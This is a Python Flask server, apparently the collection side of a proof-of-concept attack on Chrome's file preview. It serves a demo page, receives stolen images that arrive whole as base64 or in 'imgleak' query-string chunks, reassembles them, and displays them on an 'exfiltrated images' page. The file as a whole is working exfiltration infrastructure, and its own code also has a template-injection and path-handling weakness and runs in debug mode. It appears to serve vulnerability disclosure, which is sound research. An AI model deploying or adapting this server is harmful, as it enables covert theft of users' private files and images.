from flask import Flask, request, jsonify, send_file, render_template_string, send_from_directory
import base64
import os
from datetime import datetime
import re
import glob

app = Flask(__name__)

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DEMO_FOLDER = os.path.join(BASE_DIR, 'demo')
UPLOAD_FOLDER = os.path.join(BASE_DIR, 'exfiltrated_images')
CHUNKS_FOLDER = os.path.join(BASE_DIR, 'exfil_chunks')

os.makedirs(UPLOAD_FOLDER, exist_ok=True)
os.makedirs(CHUNKS_FOLDER, exist_ok=True)


@app.route('/')
def home():
    return """
    <h1>Chrome File Preview PoC Server</h1>
    <p><a href="/demo">→ Access the Demo Page</a></p>
    <p><a href="/show_images">→ View Exfiltrated Images</a></p>
    """

@app.route('/demo')
def demo_page():
    return send_from_directory(DEMO_FOLDER, 'index.html')

@app.route('/demo/<path:filename>')
def demo_static(filename):
    return send_from_directory(DEMO_FOLDER, filename)

def save_chunk(filename, idx, chunk):
    dir_path = os.path.join(CHUNKS_FOLDER, filename)
    os.makedirs(dir_path, exist_ok=True)
    chunk_path = os.path.join(dir_path, f'{int(idx):07d}.part')
    with open(chunk_path, 'w', encoding='utf-8') as f:
        f.write(chunk)
def reconstruct_image_from_chunks(filename):
    dir_path = os.path.join(CHUNKS_FOLDER, filename)
    part_files = sorted(glob.glob(os.path.join(dir_path, '*.part')))
    if not part_files:
        return None
    base64_data = ''.join(open(f, encoding='utf-8').read() for f in part_files)    
    if 'base64,' in base64_data:
        base64_data = base64_data.split('base64,')[1]
    try:
        missing_padding = len(base64_data) % 4
        if missing_padding:
            base64_data += '=' * (4 - missing_padding)
        image_bytes = base64.b64decode(base64_data)
        out_path = os.path.join(UPLOAD_FOLDER, f'{filename}.png')
        with open(out_path, 'wb') as f:
            f.write(image_bytes)
        return out_path
    except Exception:
        return None

@app.route('/image', methods=['GET', 'POST'])
def handle_image():
    if request.method == 'POST':
        data = request.get_json()
        base64_data = data.get('base64') if data else None
        if not base64_data:
            return jsonify({'error': 'base64 parameter is required'}), 400
        try:
            if 'base64,' in base64_data:
                base64_data = base64_data.split('base64,')[1]
            image_bytes = base64.b64decode(base64_data)
            filename = datetime.now().strftime('%Y%m%d_%H%M%S%f')
            filepath = os.path.join(UPLOAD_FOLDER, f'{filename}.png')           
            with open(filepath, 'wb') as f:
                f.write(image_bytes)
            if os.path.getsize(filepath) < 10 * 1024:
                os.remove(filepath)
                return jsonify({'message': 'Image too small, deleted'}), 200
            return jsonify({'message': 'Image saved', 'filename': filename}), 200
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    else:
        filenames_touched = set()
        for k, v in request.args.items():
            if re.match(r'imgleak_\d+', k):
                if '__' in v:
                    filename, chunk = v.split('__', 1)
                else:
                    filename = 'unknown'
                    chunk = v
                idx = k.split('_')[1]
                save_chunk(filename, idx, chunk)
                filenames_touched.add(filename)
        for fname in filenames_touched:
            reconstruct_image_from_chunks(fname)
        return '', 200

@app.route('/show_images')
def show_images():
    images = [f for f in os.listdir(UPLOAD_FOLDER) if f.endswith('.png')]
    imgs_html = ''.join(
        f'<div><b>{img}</b><br><img src="/imageshow/{img}" style="max-width:400px"></div><hr>' 
        for img in images
    )
    return render_template_string(f"""
    <html><body>
        <h2>Imagens Exfiltradas</h2>
        <a href="/">← Voltar</a><br><br>
        {imgs_html or "<p>No images yet.</p>"}
    </body></html>
    """)

@app.route('/imageshow/<imgfile>')
def imageshow(imgfile):
    img_path = os.path.join(UPLOAD_FOLDER, imgfile)
    if os.path.exists(img_path):
        return send_file(img_path, mimetype='image/png')
    return 'Imagem não encontrada', 404


if __name__ == '__main__':
    print("="*70)
    print("🚀 PoC server is running!")
    print("📍 Demo:        http://127.0.0.1:5000/demo")
    print("📸 Images:     http://127.0.0.1:5000/show_images")
    print("="*70)
    app.run(debug=True, port=5000)